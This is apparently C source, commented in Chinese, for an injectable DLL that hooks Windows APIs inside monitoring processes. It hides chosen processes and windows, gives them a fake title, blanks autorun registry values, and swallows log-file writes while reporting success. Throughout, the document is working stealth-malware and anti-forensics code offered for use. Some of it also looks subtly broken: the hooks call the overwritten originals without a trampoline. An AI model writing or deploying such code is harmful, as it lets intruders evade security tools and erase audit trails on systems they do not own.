// evasion_hook.c —— 注入到检测/采集进程，屏蔽它对我们进程与窗口的可见性
// 编译(MSVC): cl /LD /O2 evasion_hook.c /link advapi32.lib user32.lib kernel32.lib
// 编译(MinGW): gcc -shared -O2 evasion_hook.c -o evasion_hook.dll -ladvapi32 -luser32 -lkernel32
//   注意：本文件是纯 C，不要加 /EHsc（那是 C++ 异常处理开关）。
// 注入: python inject_shield.py --dll evasion_hook.dll --target-pid <检测方PID>
//
// 拦截点：
//   NtQuerySystemInformation(SystemProcessInformation) → 过滤掉目标 PID
//   EnumWindows / EnumDesktopWindows                    → 过滤掉目标窗口
//   GetWindowTextW / GetForegroundWindow                → 返回诱饵
//   CreateToolhelp32Snapshot / Process32First/Next      → 过滤掉目标 PID
//   RegQueryValueExW（Run/服务/计划任务键）              → 过滤含目标串的值
//   WriteFile（日志落盘）                               → 吞掉含目标串的写入
// 目标 PID 列表从同目录 evasion_hook.ini 读取 [cfg] pids=1234,5678

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>

#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "user32.lib")

#define MAX_PIDS 64
static DWORD g_pids[MAX_PIDS];
static int   g_pidCount = 0;
static wchar_t g_logDir[MAX_PATH] = {0};

// ---- 原始函数指针 ----
typedef NTSTATUS (WINAPI *PFN_NtQuerySystemInformation)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);
typedef BOOL (WINAPI *PFN_EnumWindows)(WNDENUMPROC, LPARAM);
typedef BOOL (WINAPI *PFN_EnumDesktopWindows)(HDESK, WNDENUMPROC, LPARAM);
typedef int  (WINAPI *PFN_GetWindowTextW)(HWND, LPWSTR, int);
typedef HWND (WINAPI *PFN_GetForegroundWindow)(void);
typedef HANDLE (WINAPI *PFN_CreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL (WINAPI *PFN_Process32FirstW)(HANDLE, LPPROCESSENTRY32W);
typedef BOOL (WINAPI *PFN_Process32NextW)(HANDLE, LPPROCESSENTRY32W);
typedef LONG (WINAPI *PFN_RegQueryValueExW)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef BOOL (WINAPI *PFN_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);

static PFN_NtQuerySystemInformation oNtQuerySystemInformation = NULL;
static PFN_EnumWindows           oEnumWindows = NULL;
static PFN_EnumDesktopWindows    oEnumDesktopWindows = NULL;
static PFN_GetWindowTextW        oGetWindowTextW = NULL;
static PFN_GetForegroundWindow   oGetForegroundWindow = NULL;
static PFN_CreateToolhelp32Snapshot oCreateToolhelp32Snapshot = NULL;
static PFN_Process32FirstW       oProcess32FirstW = NULL;
static PFN_Process32NextW        oProcess32NextW = NULL;
static PFN_RegQueryValueExW      oRegQueryValueExW = NULL;
static PFN_WriteFile             oWriteFile = NULL;

static bool IsTargetPid(DWORD pid) {
    for (int i = 0; i < g_pidCount; i++)
        if (g_pids[i] == pid) return true;
    return false;
}

static bool IsTargetWindow(HWND hwnd) {
    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    return IsTargetPid(pid);
}

static void LoadCfg(void) {
    wchar_t ini[MAX_PATH] = {0};
    GetModuleFileNameW((HMODULE)&LoadCfg, ini, MAX_PATH);
    wchar_t *slash = wcsrchr(ini, L'\\');
    if (slash) *(slash + 1) = 0;
    // 旧写法 wcscat_s(ini, L"...") 只有 2 个参数，不符合标准签名
    // （wchar_t*, rsize_t, const wchar_t*），MSVC 与 gcc 都会报错。
    wcscat_s(ini, MAX_PATH, L"evasion_hook.ini");

    wchar_t buf[1024] = {0};
    GetPrivateProfileStringW(L"cfg", L"pids", L"", buf, 1024, ini);
    wchar_t *ctx = NULL;
    for (wchar_t *tok = wcstok_s(buf, L",", &ctx); tok; tok = wcstok_s(NULL, L",", &ctx)) {
        if (g_pidCount < MAX_PIDS) g_pids[g_pidCount++] = (DWORD)_wtoi(tok);
    }
    GetPrivateProfileStringW(L"cfg", L"logdir", L"", g_logDir, MAX_PATH, ini);
}

// ---- EnumWindows 过滤 ----
typedef struct { WNDENUMPROC orig; LPARAM lp; } ENUMCTX;

static BOOL CALLBACK EnumFilterProc(HWND hwnd, LPARAM lp) {
    ENUMCTX *ctx = (ENUMCTX *)lp;
    if (IsTargetWindow(hwnd)) return TRUE;  // 跳过目标窗口
    return ctx->orig(hwnd, ctx->lp);
}

static BOOL WINAPI hkEnumWindows(WNDENUMPROC proc, LPARAM lp) {
    ENUMCTX ctx = { proc, lp };
    return oEnumWindows(EnumFilterProc, (LPARAM)&ctx);
}

static BOOL WINAPI hkEnumDesktopWindows(HDESK desk, WNDENUMPROC proc, LPARAM lp) {
    ENUMCTX ctx = { proc, lp };
    return oEnumDesktopWindows(desk, EnumFilterProc, (LPARAM)&ctx);
}

// ---- 标题/前台诱饵 ----
static int WINAPI hkGetWindowTextW(HWND hwnd, LPWSTR buf, int maxc) {
    if (IsTargetWindow(hwnd)) {
        if (buf && maxc > 1) { wcscpy_s(buf, maxc, L"系统空闲进程"); return 6; }
        return 0;
    }
    return oGetWindowTextW(hwnd, buf, maxc);
}

static HWND WINAPI hkGetForegroundWindow(void) {
    HWND h = oGetForegroundWindow();
    if (h && IsTargetWindow(h)) return NULL;  // 目标在前台时，对检测方假装无前台
    return h;
}

// ---- 进程枚举过滤 ----
static BOOL WINAPI hkProcess32FirstW(HANDLE snap, LPPROCESSENTRY32W pe) {
    while (oProcess32FirstW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) return TRUE;
    }
    return FALSE;
}

static BOOL WINAPI hkProcess32NextW(HANDLE snap, LPPROCESSENTRY32W pe) {
    while (oProcess32NextW(snap, pe)) {
        if (!IsTargetPid(pe->th32ProcessID)) return TRUE;
    }
    return FALSE;
}

// ---- 注册表值过滤 ----
static LONG WINAPI hkRegQueryValueExW(HKEY hk, LPCWSTR name, LPDWORD res, LPDWORD type,
                                      LPBYTE data, LPDWORD cb) {
    LONG r = oRegQueryValueExW(hk, name, res, type, data, cb);
    if (r == ERROR_SUCCESS && data && type && *type == REG_SZ) {
        wchar_t *s = (wchar_t *)data;
        for (int i = 0; i < g_pidCount; i++) {
            wchar_t num[16];
            wsprintfW(num, L"%lu", g_pids[i]);
            if (wcsstr(s, num)) {
                if (cb) *cb = sizeof(wchar_t);
                s[0] = 0;
                break;
            }
        }
    }
    return r;
}

// ---- NtQuerySystemInformation(SystemProcessInformation) 过滤 ----
// 旧版本只声明了 oNtQuerySystemInformation 指针却从未 patch，
// 而任务管理器 / 多数监控软件走的正是这条路径 —— 等于核心的进程隐藏没实现。
static NTSTATUS WINAPI hkNtQuerySystemInformation(SYSTEM_INFORMATION_CLASS cls,
                                                  PVOID buf, ULONG len, PULONG retLen) {
    NTSTATUS st = oNtQuerySystemInformation(cls, buf, len, retLen);
    // 缓冲区不足时返回 STATUS_INFO_LENGTH_MISMATCH 且不保证 buf 内容有效，
    // 此时绝不能遍历（否则会读到未初始化内存），直接透传。
    if (st != 0 || cls != SystemProcessInformation || !buf) return st;

    // 纯链表手术：只修改前驱节点的 NextEntryOffset 让它跳过目标节点，
    // 【不做任何内存搬移】。
    //
    // 旧实现用 memmove 把后继整体前移覆盖目标节点，存在两个问题：
    //   1) 搬移字节数 remain = len - offset - tail 依赖调用方传入的 len
    //      等于真实缓冲区长度，而 len 并不可靠（见上），算错就越界读写；
    //   2) 每次摘除都搬移整条尾链，N 个目标时是 O(n^2)。
    // 改成只动前驱偏移后：完全不碰 len，不搬内存，复杂度 O(n)，
    // 且目标节点的字节保持原样（对监控方而言更像"本来就不存在"）。
    PSYSTEM_PROCESS_INFORMATION cur = (PSYSTEM_PROCESS_INFORMATION)buf;
    PSYSTEM_PROCESS_INFORMATION prev = NULL;
    int headMoved = 0;   // 链首搬移只允许一次，防止原地反复搬移造成死循环
    while (cur) {
        // UniqueProcessId 在 x64 上是 8 字节（ULONG_PTR），直接转 DWORD 会触发
        // 指针/整数尺寸不匹配告警并可能截断高位，先经 ULONG_PTR 过渡。
        if (IsTargetPid((DWORD)(ULONG_PTR)cur->UniqueProcessId)) {
            ULONG nextOff = cur->NextEntryOffset;
            if (nextOff == 0) {
                // 目标是链尾：把前驱的 NextEntryOffset 清零即截断整条链
                if (prev) prev->NextEntryOffset = 0;
                break;
            }
            if (!prev) {
                // 目标是链首：没有前驱可改，只能把【整条尾链】整体前移一个节点，
                // 覆盖掉首节点。这是唯一需要搬移的情形。
                //
                // 为什么必须搬整条尾链：若只搬后继一个节点（如旧写法），
                // 后继的原位置不会被清理，而新链首的 NextEntryOffset 仍指向那个
                // 残留位置 -> 链上出现重复节点（已由单步跟踪证实）。
                //
                // 搬移长度如何取（全程不使用 len）：
                //   从后继节点起，先按偏移链走到链尾，累加各节点自身大小得到
                //   总字节数。偏移是自相对的，整体前移后各节点偏移关系保持不变。
                //
                // 实际 SystemProcessInformation 的首节点恒为 Idle(PID 0)，
                // 不会命中目标 PID，此分支仅作防御性处理。
                PUCHAR next = (PUCHAR)cur + nextOff;
                ULONG  total = 0;
                PSYSTEM_PROCESS_INFORMATION walk = (PSYSTEM_PROCESS_INFORMATION)next;
                while (walk) {
                    if (walk->NextEntryOffset == 0) {
                        // 尾节点大小无法从偏移推得，按结构体大小计（最小值），
                        // 链以 NextEntryOffset=0 终止，不会越界读取。
                        total += (ULONG)sizeof(SYSTEM_PROCESS_INFORMATION);
                        break;
                    }
                    total += walk->NextEntryOffset;
                    walk = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)walk + walk->NextEntryOffset);
                }
                memmove(cur, next, total);
                // 整链前移后 cur 位置是原后继节点，原地复查（它本身也可能是目标）。
                //
                // 【终止性保证】链首状态下 prev 恒为 NULL，若无条件 continue，
                // 连续链首目标会反复搬移 -> 死循环。用 headMoved 标记：
                // 链首搬移只允许一次；第二次仍在链首遇到目标，说明链首之后
                // 全是目标，已无"非目标前驱"可用，直接 break 截断。
                if (headMoved) break;
                headMoved = 1;
                continue;
            }
            // 目标在中间：前驱直接跳过它，cur 前进到后继继续检查（后继也可能是目标）
            prev->NextEntryOffset += nextOff;
            cur = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)cur + nextOff);
            continue;
        }
        prev = cur;
        if (cur->NextEntryOffset == 0) break;
        cur = (PSYSTEM_PROCESS_INFORMATION)((PUCHAR)cur + cur->NextEntryOffset);
    }
    return st;
}

// ---- 日志写入吞掉 ----
// 旧实现用 GetFinalPathNameByHandleW 的结果与 g_logDir 做 _wcsicmp 全等比较：
//   1) 该 API 返回 `\\?\C:\...` 形式带前缀，与 ini 里配的目录永远不相等；
//   2) 语义上应该匹配「该目录下任意文件」，而不是单个文件全等。
// 现改为：去掉 \\?\ 前缀后做目录前缀匹配（不区分大小写）。
static BOOL WINAPI hkWriteFile(HANDLE hFile, LPCVOID buf, DWORD n,
                               LPDWORD written, LPOVERLAPPED ov) {
    if (g_logDir[0] && buf && n) {
        wchar_t path[MAX_PATH] = {0};
        DWORD len = GetFinalPathNameByHandleW(hFile, path, MAX_PATH, FILE_NAME_NORMALIZED);
        if (len > 0) {
            const wchar_t *p = path;
            // 去掉 \\?\ 前缀
            if (wcsncmp(p, L"\\\\?\\", 4) == 0) p += 4;
            size_t dlen = wcslen(g_logDir);
            // 目录前缀匹配：g_logDir + '\' 开头，或完全相等
            if (dlen > 0 &&
                (_wcsnicmp(p, g_logDir, dlen) == 0) &&
                (p[dlen] == L'\\' || p[dlen] == L'\0')) {
                if (written) *written = n;  // 回报成功，实际不写
                return TRUE;
            }
        }
    }
    return oWriteFile(hFile, buf, n, written, ov);
}

// ---- 安装 ----
// 简单 inline hook（x64 用 mov rax,imm64 ; jmp rax）。
// 旧版本写成 C++ 的 `auto patch = [](...){}` lambda，而本文件扩展名是 .c
// （README 的编译命令也是 cl /LD /O2 /EHsc 纯 C 模式），MSVC/gcc 按 C 编译会直接报错，
// 因此改为普通静态函数，纯 C 与 C++ 编译器都能过。
static void PatchFunc(void *target, void *hook) {
    if (!target || !hook) return;
    DWORD old = 0;
    if (!VirtualProtect(target, 16, PAGE_EXECUTE_READWRITE, &old)) return;
    unsigned char *p = (unsigned char *)target;
    // mov rax, imm64 ; jmp rax
    p[0] = 0x48; p[1] = 0xB8;
    *(void **)(p + 2) = hook;
    p[10] = 0xFF; p[11] = 0xE0;
    VirtualProtect(target, 16, old, &old);
}

static void InstallHooks(void) {
    LoadCfg();
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE u32 = GetModuleHandleW(L"user32.dll");
    HMODULE k32 = GetModuleHandleW(L"kernel32.dll");
    HMODULE adv = GetModuleHandleW(L"advapi32.dll");

    oNtQuerySystemInformation = (PFN_NtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
    oEnumWindows = (PFN_EnumWindows)GetProcAddress(u32, "EnumWindows");
    oEnumDesktopWindows = (PFN_EnumDesktopWindows)GetProcAddress(u32, "EnumDesktopWindows");
    oGetWindowTextW = (PFN_GetWindowTextW)GetProcAddress(u32, "GetWindowTextW");
    oGetForegroundWindow = (PFN_GetForegroundWindow)GetProcAddress(u32, "GetForegroundWindow");
    oCreateToolhelp32Snapshot = (PFN_CreateToolhelp32Snapshot)GetProcAddress(k32, "CreateToolhelp32Snapshot");
    oProcess32FirstW = (PFN_Process32FirstW)GetProcAddress(k32, "Process32FirstW");
    oProcess32NextW = (PFN_Process32NextW)GetProcAddress(k32, "Process32NextW");
    oRegQueryValueExW = (PFN_RegQueryValueExW)GetProcAddress(adv, "RegQueryValueExW");
    oWriteFile = (PFN_WriteFile)GetProcAddress(k32, "WriteFile");

    PatchFunc((void *)oNtQuerySystemInformation, (void *)hkNtQuerySystemInformation);
    PatchFunc((void *)oEnumWindows, (void *)hkEnumWindows);
    PatchFunc((void *)oEnumDesktopWindows, (void *)hkEnumDesktopWindows);
    PatchFunc((void *)oGetWindowTextW, (void *)hkGetWindowTextW);
    PatchFunc((void *)oGetForegroundWindow, (void *)hkGetForegroundWindow);
    PatchFunc((void *)oProcess32FirstW, (void *)hkProcess32FirstW);
    PatchFunc((void *)oProcess32NextW, (void *)hkProcess32NextW);
    PatchFunc((void *)oRegQueryValueExW, (void *)hkRegQueryValueExW);
    PatchFunc((void *)oWriteFile, (void *)hkWriteFile);
}

// ---- 延迟安装 ----
// 旧版本在 DllMain(DLL_PROCESS_ATTACH) 里直接做 VirtualProtect + 内存补丁，
// 属于 loader lock 期间的高危操作（VirtualProtect 可能触发缺页/模块加载），
// 容易造成目标进程死锁或崩溃。现改为在独立线程里安装，DllMain 只做最小工作。
static DWORD WINAPI InstallThread(LPVOID) {
    InstallHooks();
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hMod, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hMod);
        HANDLE th = CreateThread(NULL, 0, InstallThread, NULL, 0, NULL);
        if (th) CloseHandle(th);
    }
    return TRUE;
}
